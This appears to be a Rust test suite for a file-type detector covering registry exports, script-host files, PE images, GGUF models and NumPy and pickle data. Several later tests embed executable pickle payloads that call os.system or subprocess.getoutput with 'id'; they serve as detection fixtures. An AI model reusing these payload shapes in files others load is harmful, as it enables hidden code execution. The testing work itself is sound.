    utf16.extend(header.encode_utf16().flat_map(u16::to_le_bytes));
    let mut utf8 = UTF8_BOM.to_vec();
    utf8.extend_from_slice(header.as_bytes());
    for data in [utf16, utf8] {
        assert_eq!(
            detect_from_content(Path::new("export.reg"), &data),
            Some((FileType::Reg, DetectionSource::Magic))
        );
        assert_eq!(
            crate::fileid::detect(Path::new("export.reg"), &data).map(|d| d.file_type),
            Some(FileType::Reg)
        );
    }
}

/// Every header spelling under its own `.reg` name is consistent with
/// the extension. Before `.reg` was in the extension table, each one
/// reported a mismatch against an unknown extension.
#[test]
fn reg_extension_agrees_with_every_header_spelling() {
    let body = "\r\n\r\n[HKEY_CURRENT_USER\\X]\r\n\"A\"=dword:00000001\r\n";
    let modern = format!("Windows Registry Editor Version 5.00{body}");
    let mut utf16 = vec![0xFF, 0xFE];
    utf16.extend(modern.encode_utf16().flat_map(u16::to_le_bytes));
    let mut utf8_bom = UTF8_BOM.to_vec();
    utf8_bom.extend_from_slice(modern.as_bytes());
    let regedit4 = format!("REGEDIT4{body}").into_bytes();
    for data in [utf16, utf8_bom, modern.into_bytes(), regedit4] {
        let det = crate::fileid::detect(Path::new("Export.REG"), &data).unwrap();
        assert_eq!(det.file_type, FileType::Reg);
        assert_eq!(det.source, DetectionSource::Magic);
        assert!(!det.extension_mismatch());
        let id = crate::FileId::from_path_and_bytes(Path::new("export.reg"), &data);
        assert_eq!(id.file_type().label(), "reg");
        assert!(!id.extension_mismatch());
    }
}

/// The header defines the format, so a `.reg` name on anything else is
/// a mismatch, and the body is typed by its content.
#[test]
fn reg_extension_without_a_header_is_a_mismatch() {
    let prose = b"These notes describe how the settings were changed last week.\n";
    let det = crate::fileid::detect(Path::new("notes.reg"), prose).unwrap();
    assert_eq!(det.file_type, FileType::Text);
    assert!(det.extension_mismatch());
    assert_eq!(det.extension_type(), Some(FileType::Reg));
    // An empty file has nothing to contradict its name.
    let empty = crate::fileid::detect(Path::new("empty.reg"), b"").unwrap();
    assert_eq!(empty.file_type, FileType::Reg);
    assert!(!empty.extension_mismatch());
}

/// Package-registry metadata keeps `registry`; it shares nothing with a
/// registry export but the word.
#[test]
fn package_registry_metadata_is_not_a_registry_export() {
    let doc = br#"{"ecosystem":"npm","name":"left-pad","version":"1.3.0"}"#;
    let det = crate::fileid::detect(Path::new("left-pad@1.3.0.registry.json"), doc).unwrap();
    assert_eq!(det.file_type, FileType::Registry);
    assert_eq!(det.file_type.label(), "registry");
    assert_eq!(FileType::from_label("reg"), Some(FileType::Reg));
    assert!(FileType::Registry.is_structured_data());
    assert!(!FileType::Reg.is_structured_data());
}

// ── windows script host ──
#[test]
fn character_references_resolve() {
    assert_eq!(decode_char_refs(b"&#86;&#66;&#x53;cript"), "VBScript");
    // A malformed reference is left as it is.
    assert_eq!(decode_char_refs(b"&#zz;x"), "&#zz;x");
}

#[test]
fn attribute_values() {
    assert_eq!(
        attribute_value(b" language='JScript' src=x", b"language"),
        Some(&b"JScript"[..])
    );
    assert_eq!(
        attribute_value(b"\r\nlanguage = \"VBScript\"", b"language"),
        Some(&b"VBScript"[..])
    );
    assert_eq!(
        attribute_value(b" language=VBS/", b"language"),
        Some(&b"VBS"[..])
    );
    // `xlanguage` is a different attribute.
    assert_eq!(
        attribute_value(b" xlanguage=\"VBScript\"", b"language"),
        None
    );
}

#[test]
fn script_host_roots_only() {
    let job = b"<component>\n<script language=\"VBScript\">x = 1</script>\n</component>\n";
    assert_eq!(windows_script_host(job), Some(FileType::Vbs));
    // No language, or one the host does not run: not claimed.
    assert_eq!(
        windows_script_host(b"<job><script>x = 1</script></job>"),
        None
    );
    assert_eq!(
        windows_script_host(b"<job><script language=\"PerlScript\">1;</script></job>"),
        None
    );
    // Other XML is left to the XML arm.
    assert_eq!(
        windows_script_host(b"<?xml version=\"1.0\"?><rss><script language=\"VBScript\"/></rss>"),
        None
    );
}

#[test]
fn dib_header_versions() {
    let header = |size: u32, planes: u16, bits: u16| {
        let mut h = size.to_le_bytes().to_vec();
        h.resize(40, 0);
        let at = if size == 12 { 8 } else { 12 };
        h[at..at + 2].copy_from_slice(&planes.to_le_bytes());
        h[at + 2..at + 4].copy_from_slice(&bits.to_le_bytes());
        h
    };
    for size in [12, 16, 40, 52, 56, 64, 108, 124] {
        assert!(looks_like_dib_header(&header(size, 1, 8)), "size {size}");
    }
    assert!(!looks_like_dib_header(&header(41, 1, 8)));
    assert!(!looks_like_dib_header(&header(40, 0, 8)));
    assert!(!looks_like_dib_header(&header(40, 1, 3)));
    assert!(!looks_like_dib_header(&[40, 0, 0]));
}

/// LZMA-alone dictionaries are 2^n or 2^n + 2^(n-1), from 4 KiB to 1.5 GiB.
#[test]
fn lzma_alone_accepts_both_dictionary_shapes_within_bounds() {
    let header = |dict: u32| {
        let mut h = vec![0x5D];
        h.extend_from_slice(&dict.to_le_bytes());
        h.extend_from_slice(&u64::MAX.to_le_bytes());
        h.push(0);
        h
    };
    for dict in [1 << 12, 1 << 23, 1 << 30, 3 << 11, 3 << 22, 3 << 29] {
        assert_eq!(
            content_type("blob", &header(dict)),
            Some(FileType::Lzma),
            "dictionary {dict:#x}"
        );
    }
    for dict in [1 << 11, 1 << 31, 3 << 10, 3 << 30, 5 << 20, 0] {
        assert_ne!(
            content_type("blob", &header(dict)),
            Some(FileType::Lzma),
            "dictionary {dict:#x}"
        );
    }
}

/// Every MZ reader follows `e_lfanew` by one rule: it closes the 64-byte DOS
/// header, so an offset inside that header names no new header.
#[test]
fn e_lfanew_inside_the_dos_header_names_no_new_header() {
    let image = |e_lfanew: u32, at: usize, signature: &[u8]| {
        let mut b = vec![0u8; 0x80];
        b[..2].copy_from_slice(b"MZ");
        b[0x3c..0x40].copy_from_slice(&e_lfanew.to_le_bytes());
        b[at..at + signature.len()].copy_from_slice(signature);
        b
    };
    assert!(looks_like_ne_executable(&image(0x40, 0x40, b"NE")));
    assert!(!looks_like_ne_executable(&image(0x20, 0x20, b"NE")));
    assert!(has_extended_mz_header(&image(0x40, 0x40, b"LE")));
    assert!(!has_extended_mz_header(&image(0x20, 0x20, b"LE")));
    let mut shifted = vec![0u8; 4];
    shifted.extend_from_slice(&image(0x40, 0x40, b"PE\0\0"));
    assert_eq!(content_type("blob", &shifted), Some(FileType::Pe));
    let mut inside = vec![0u8; 4];
    inside.extend_from_slice(&image(0x20, 0x20, b"PE\0\0"));
    assert_ne!(content_type("blob", &inside), Some(FileType::Pe));
}

/// FSG puts the NT headers at 0x0c, inside the DOS header: still a PE when
/// they describe one, but not a bare signature there.
#[test]
fn nt_headers_overlapping_the_dos_header_are_pe() {
    let image = |machine: u16, magic: u16, sections: u16| {
        let mut b = vec![0u8; 0x200];
        b[..2].copy_from_slice(b"MZ");
        b[0x0c..0x10].copy_from_slice(b"PE\0\0");
        b[0x10..0x12].copy_from_slice(&machine.to_le_bytes());
        b[0x12..0x14].copy_from_slice(&sections.to_le_bytes());
        b[0x20..0x22].copy_from_slice(&0xe0u16.to_le_bytes());
        b[0x22..0x24].copy_from_slice(&0x010fu16.to_le_bytes());
        b[0x24..0x26].copy_from_slice(&magic.to_le_bytes());
        // `e_lfanew` shares its bytes with the optional header.
        b[0x3c..0x40].copy_from_slice(&0x0cu32.to_le_bytes());
        b
    };
    assert_eq!(
        content_type("a.exe", &image(0x014c, 0x010b, 2)),
        Some(FileType::Pe)
    );
    assert_ne!(
        content_type("a.exe", &image(0, 0x010b, 2)),
        Some(FileType::Pe)
    );
    assert_ne!(
        content_type("a.exe", &image(0x014c, 0x020b, 2)),
        Some(FileType::Pe)
    );
    assert_ne!(
        content_type("a.exe", &image(0x014c, 0x010b, 0)),
        Some(FileType::Pe)
    );
}

#[test]
fn script_host_unterminated_script_tags_are_read_once() {
    // A `<script` whose `>` is far off, or absent, must not have the rest
    // of the window read for its attributes once per `<script` in it.
    let mut data = b"<job>".to_vec();
    while data.len() < WSH_SCRIPT_WINDOW {
        data.extend_from_slice(b"<script l");
    }
    let started = std::time::Instant::now();
    assert_eq!(windows_script_host(&data), None);
    data.truncate(WSH_SCRIPT_WINDOW - 1);
    data.push(b'>');
    assert_eq!(windows_script_host(&data), None);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(2),
        "took {:?}",
        started.elapsed()
    );
}

#[test]
fn char_refs_without_digits_are_skipped_in_one_pass() {
    // No `&#` may search the rest of the value for a `;`.
    let mut value = b"&#".repeat(WSH_SCRIPT_WINDOW / 2);
    value.push(b';');
    let started = std::time::Instant::now();
    assert_eq!(decode_char_refs(&value).len(), value.len());
    assert!(
        started.elapsed() < std::time::Duration::from_secs(2),
        "took {:?}",
        started.elapsed()
    );
    assert_eq!(decode_char_refs(b"&#86;B&#x53;"), "VBS");
    assert_eq!(decode_char_refs(b"&#0000086;&#8 6;"), "V&#8 6;");
}

/// A one-section i386 image whose `PE\0\0` was overwritten (`TL\0\0`).
fn damaged_signature_fixture() -> Vec<u8> {
    let mut data = vec![0u8; 0x400];
    data[..2].copy_from_slice(b"MZ");
    data[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    data[0x80..0x84].copy_from_slice(b"TL\0\0");
    data[0x84..0x86].copy_from_slice(&0x14cu16.to_le_bytes());
    data[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
    data[0x94..0x96].copy_from_slice(&0xe0u16.to_le_bytes());
    data[0x96..0x98].copy_from_slice(&0x102u16.to_le_bytes());
    data[0x98..0x9a].copy_from_slice(&0x10bu16.to_le_bytes());
    data[0xa8..0xac].copy_from_slice(&0x1000u32.to_le_bytes());
    data[0xd0..0xd4].copy_from_slice(&0x2000u32.to_le_bytes());
    data[0xd4..0xd8].copy_from_slice(&0x200u32.to_le_bytes());
    let sec = &mut data[0x178..0x1a0];
    sec[..5].copy_from_slice(b".text");
    sec[8..12].copy_from_slice(&0x200u32.to_le_bytes());
    sec[12..16].copy_from_slice(&0x1000u32.to_le_bytes());
    sec[16..20].copy_from_slice(&0x200u32.to_le_bytes());
    sec[20..24].copy_from_slice(&0x200u32.to_le_bytes());
    sec[36..40].copy_from_slice(&0x60000020u32.to_le_bytes());
    data[0x200] = 0xc3;
    data
}

#[test]
fn damaged_pe_signature_is_still_pe() {
    let mut data = damaged_signature_fixture();
    for signature in [*b"TL\0\0", *b"ABCD", [0; 4]] {
        data[0x80..0x84].copy_from_slice(&signature);
        for name in ["sample", "sample.exe", "notes.txt"] {
            let (ft, _) = detect_from_content(Path::new(name), &data).unwrap();
            assert_eq!(ft, FileType::Pe, "{name}");
        }
    }
}

#[test]
fn damaged_pe_requires_stored_executable_entry() {
    let data = damaged_signature_fixture();
    for (offset, replacement) in [
        (0x3c, u32::MAX),    // out-of-bounds NT header
        (0x94, 0),           // missing optional header
        (0xa8, 0x1800),      // entry outside stored section bytes
        (0xd0, 0x1000),      // section outside declared image
        (0x188, 0),          // no stored code
        (0x18c, 0x300),      // raw section exceeds file
        (0x19c, 0x40000040), // non-executable section
    ] {
        let mut invalid = data.clone();
        invalid[offset..offset + 4].copy_from_slice(&replacement.to_le_bytes());
        assert!(
            !coherent_pe_with_damaged_signature(&invalid),
            "offset {offset:x}"
        );
    }
    assert!(!coherent_pe_with_damaged_signature(&data[..0x3ff]));
    assert!(!coherent_pe_with_damaged_signature(
        b"MZ = 8    # ordinary text\n"
    ));
}

// ── gguf ──
#[test]
fn gguf_header_is_gguf_under_any_name() {
    let data = *b"GGUF\x03\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00";
    for path in ["model.gguf", "Qwen3-Q4_K_M.bin", "sample"] {
        assert_eq!(
            detect_from_content(Path::new(path), &data).map(|(ft, _)| ft),
            Some(FileType::Gguf)
        );
    }
    for bad in [
        &b"GGUF\x00\x00\x00\x03"[..],
        b"GGUF\x07\x00\x00\x00",
        b"GGUF\x03\x00",
    ] {
        assert_ne!(
            detect_from_content(Path::new("model.gguf"), bad).map(|(ft, _)| ft),
            Some(FileType::Gguf)
        );
    }
    assert_eq!(
        detect_from_content(Path::new("a.gif"), b"GIF89a\x01\x00").map(|(ft, _)| ft),
        Some(FileType::Gif)
    );
}

fn npy_fixture(version: u8, descr: &str, payload: &[u8]) -> Vec<u8> {
    let header_body = format!("{{'descr': {descr}, 'fortran_order': False, 'shape': (1,), }}");
    let prefix_len = if version == 1 { 10 } else { 12 };
    let pad_total = ((prefix_len + header_body.len() + 1).div_ceil(64)) * 64 - prefix_len;
    let mut header = header_body.into_bytes();
    while header.len() + 1 < pad_total {
        header.push(b' ');
    }
    header.push(b'\n');

    let mut out = Vec::new();
    out.extend_from_slice(b"\x93NUMPY");
    out.push(version);
    out.push(0);
    if version == 1 {
        out.extend_from_slice(&(header.len() as u16).to_le_bytes());
    } else {
        out.extend_from_slice(&(header.len() as u32).to_le_bytes());
    }
    out.extend_from_slice(&header);
    out.extend_from_slice(payload);
    out
}

#[test]
fn npy_object_array_is_pickle_but_numeric_npy_is_not() {
    let pickle_body = b"\x80\x03cos\nsystem\nq\x00X\x02\x00\x00\x00id\x85R.";
    for (version, descr) in [
        (1, "'|O'"),
        (2, "'|O'"),
        (1, "'O'"),
        (1, "[('a', '<i4'), ('b', '|O')]"),
    ] {
        let npy = npy_fixture(version, descr, pickle_body);
        assert!(npy_pickle_offset(&npy).is_some(), "v{version} {descr}");
        assert_eq!(
            detect_from_content(Path::new("weights.npy"), &npy).map(|(ft, _)| ft),
            Some(FileType::Pickle),
            "v{version} {descr}"
        );
        // Benign convention: `.npy` carrying a validated object-dtype pickle is not a mismatch.
        let id = crate::FileId::from_path_and_bytes(Path::new("weights.npy"), &npy);
        assert_eq!(id.file_type(), FileType::Pickle);
        assert!(!id.extension_mismatch());
    }

    // Numeric and Unicode NumPy arrays never invoke pickle and must stay non-Pickle.
    for descr in ["'<f4'", "'<f8'", "'<i8'", "'|u1'", "'<U8'"] {
        let npy = npy_fixture(1, descr, &[0u8; 16]);
        assert!(npy_pickle_offset(&npy).is_none(), "{descr}");
        assert_ne!(
            detect_from_content(Path::new("tensor.npy"), &npy).map(|(ft, _)| ft),
            Some(FileType::Pickle),
            "{descr}"
        );
    }
}

#[test]
fn protocol0_and_extensionless_executable_pickles_detected_without_text_fps() {
    let samples: &[(&str, &[u8])] = &[
        // Protocol 0 GLOBAL + REDUCE
        ("payload.bin", b"cos\nsystem\n(S'id'\ntR."),
        ("payload.txt", b"cos\nsystem\n(S'id'\ntR.\n"),
        // Protocol 0 INST
        ("sample", b"(S'id'\nios\nsystem\n."),
        // Protocol 1 binary GLOBAL + REDUCE
        (
            "sample.dat",
            b"cposix\nsystem\nq\x00(X\x02\x00\x00\x00idq\x01tq\x02Rq\x03.",
        ),
        // Extensionless Protocol 3 executable pickle
        (
            "dataset.bin",
            b"\x80\x03csubprocess\ngetoutput\nX\x02\x00\x00\x00id\x85R.",
        ),
        // Frameless Protocol 4 executable pickle without extension (e.g. decompressed .joblib stem)
        (
            "model-gzip",
            b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x02id\x85R.",
        ),
        // Headerless Protocol 4 STACK_GLOBAL + REDUCE
        ("raw.dat", b"\x8c\x02os\x8c\x06system\x93\x8c\x02id\x85R."),
    ];
    for (name, bytes) in samples {
        assert_eq!(
            detect_from_content(Path::new(name), bytes).map(|(ft, _)| ft),
            Some(FileType::Pickle),
            "expected Pickle for {name}"
        );
    }

    // Ordinary text, source code, Lisp, and pathological `(` buffers must never match.
    let parens = vec![b'('; 1 << 16];
    let non_pickles: &[(&str, &[u8])] = &[
        ("script.py", b"class Foo:\n    pass\n."),
        ("app.js", b"const x = 1;\nconsole.log(x);\n"),
        ("notes.txt", b"continue\nbreak\n."),
        ("expr.lisp", b"(defn foo (x) (+ x 1))\n"),
        ("parens.txt", &parens),
        // Benign data-only Protocol 2 dict under non-pickle name stays None.
        ("x.bin", b"\x80\x02}q\x00(X\x01\x00\x00\x00aq\x01K\x01u."),
    ];
    for (name, bytes) in non_pickles {
        assert_ne!(
            detect_from_content(Path::new(name), bytes).map(|(ft, _)| ft),
            Some(FileType::Pickle),
            "false positive Pickle on {name}"
        );
    }
}

#[test]
fn zlib_compressed_joblib_pickle_is_zlib_without_mismatch() {
    use flate2::{Compression, write::ZlibEncoder};
    use std::io::Write;

    let pkl = b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x02id\x85R.";
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(pkl).unwrap();
    let zbytes = enc.finish().unwrap();

    let id = crate::FileId::from_path_and_bytes(Path::new("model.joblib"), &zbytes);
    assert_eq!(id.file_type(), FileType::Zlib);
    assert!(!id.extension_mismatch());

    // Arbitrary zlib-compressed prose must NOT be claimed as Zlib by the pickle check.
    let mut prose_enc = ZlibEncoder::new(Vec::new(), Compression::default());
    prose_enc
        .write_all(b"The quick brown fox jumps over the lazy dog.\n")
        .unwrap();
    let zprose = prose_enc.finish().unwrap();
    assert_ne!(
        detect_from_content(Path::new("notes.bin"), &zprose).map(|(ft, _)| ft),
        Some(FileType::Zlib)
    );
}
